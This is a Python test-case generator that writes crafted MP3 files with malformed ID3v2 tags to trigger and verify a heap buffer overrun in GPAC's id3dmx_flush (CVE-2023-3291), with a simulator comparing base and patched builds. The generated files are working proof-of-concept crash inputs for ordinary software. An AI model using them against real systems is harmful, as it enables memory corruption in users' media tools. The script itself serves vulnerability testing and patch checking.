#!/usr/bin/env python3
"""Generate MP3 files that probe the id3dmx_flush buffer-size invariant of
gpac.cve-2023-3291.

Usage: python3 id3flush_make_cases.py OUTDIR AUDIO_TAIL [POC]

OUTDIR receives one <case>.mp3 per generated case and, if POC is given, a
copy named poc.mp3. AUDIO_TAIL is a file of valid MPEG-1 Layer 3 audio
frames (extracted from the dataset PoC) appended after every crafted ID3v2
tag so MP4Box creates an output pid and flushes the tag.

The defect is in id3dmx_flush (src/filters/reframe_mp3.c): for each ID3
frame it reallocates the scratch buffer _buf only when `buf_alloc <= fsize`,
then writes fsize bytes into _buf+1 and the two terminators _buf[fsize+1]
and _buf[fsize+2]. Those writes need buf_alloc >= fsize+3. When a preceding
frame left buf_alloc at fsize+1 or fsize+2 the guard is false, no realloc
happens, and _buf[fsize+1]/_buf[fsize+2] overrun the heap region. The
developer patch changes the guard to `buf_alloc <= fsize+2`.

Each case is a sequence of ID3 frame sizes. The generator simulates the
base-build allocator and records, per case, whether the base build writes
out of bounds (and at which frame), so predictions can be derived from the
same model (see scripts/id3flush_predictions.py).
"""
import sys
from pathlib import Path

FRAME_FLAGS = b"\x00\x00"


def synchsafe(n):
    return bytes([(n >> 21) & 0x7f, (n >> 14) & 0x7f, (n >> 7) & 0x7f, n & 0x7f])


def frame(tag, fsize):
    assert len(tag) == 4
    return tag + synchsafe(fsize) + FRAME_FLAGS + (b"A" * fsize)


def id3_tag(frame_sizes):
    """Build an ID3v2.4 tag whose frames have the given data sizes.

    Frame ids are non-text, non-standard four-character codes (first byte
    'Z', never 'T', TXXX or APIC), so id3dmx_flush stores each frame with
    gf_filter_pid_set_property_dyn and performs no tag-specific parsing."""
    body = b""
    for i, fsize in enumerate(frame_sizes):
        tag = b"ZZ" + bytes([0x41 + (i // 26), 0x41 + (i % 26)])
        body += frame(tag, fsize)
    tag_size = len(body)
    return b"ID3" + bytes([4, 0, 0]) + synchsafe(tag_size) + body


def base_oob(frame_sizes):
    """Simulate the base-build allocator; return the index of the first
    frame whose terminator writes overrun buf_alloc, or -1 if none."""
    buf_alloc = 0
    for i, fsize in enumerate(frame_sizes):
        if buf_alloc <= fsize:          # base guard
            buf_alloc = fsize + 3
        if buf_alloc < fsize + 3:        # _buf[fsize+2] needs fsize+3
            return i
    return -1


def patched_oob(frame_sizes):
    buf_alloc = 0
    for i, fsize in enumerate(frame_sizes):
        if buf_alloc <= fsize + 2:       # developer patch guard
            buf_alloc = fsize + 3
        if buf_alloc < fsize + 3:
            return i
    return -1


# (name, [frame sizes]) ; grouped by name prefix for the case table.
CASES = []


def add(name, sizes):
    CASES.append((name, sizes))


# single frame: the first frame always reallocates (buf_alloc 0), never OOB.
for f in (1, 2, 3, 5, 6, 7, 8, 20, 100):
    add(f"single_f{f}", [f])

# pair delta sweep: frame A fixed at 10 sets buf_alloc 13, frame B = 10+delta.
for delta in (-2, -1, 0, 1, 2, 3, 4):
    add(f"pair_d{delta:+d}".replace("+", "p").replace("-", "m"), [10, 10 + delta])

# boundary: the exact small sizes of the dataset PoC's 8-byte region.
add("boundary_5_7", [5, 7])   # buf_alloc 8 == fsize+1, _buf[8] OOB (the PoC)
add("boundary_6_7", [6, 7])   # buf_alloc 9 == fsize+2, _buf[9] OOB
add("boundary_5_6", [5, 6])   # buf_alloc 8 == fsize+2, _buf[8] OOB
add("boundary_5_5", [5, 5])   # buf_alloc 8 >= 8, safe

# three frames: the controlling realloc is not the immediate predecessor.
add("three_10_3_11", [10, 3, 11])    # A controls (13), B=11 OOB at frame 2
add("three_10_20_21", [10, 20, 21])  # M controls (23), B=21 OOB at frame 2
add("three_10_5_9", [10, 5, 9])      # no OOB

# a long run of equal sizes then a +1 step (buf_alloc carried across many).
add("run_equal_then_step", [12, 12, 12, 12, 13])  # last frame OOB


def main():
    outdir = Path(sys.argv[1])
    audio = Path(sys.argv[2]).read_bytes()
    outdir.mkdir(parents=True, exist_ok=True)
    manifest = []
    for name, sizes in CASES:
        data = id3_tag(sizes) + audio
        (outdir / f"{name}.mp3").write_bytes(data)
        manifest.append((name, sizes, base_oob(sizes), patched_oob(sizes)))
    if len(sys.argv) > 3:
        (outdir / "poc.mp3").write_bytes(Path(sys.argv[3]).read_bytes())
        manifest.append(("poc", "dataset", 2, -1))
    for name, sizes, b, p in manifest:
        print(f"{name}\tsizes={sizes}\tbase_oob_frame={b}\tpatched_oob_frame={p}")


if __name__ == "__main__":
    main()
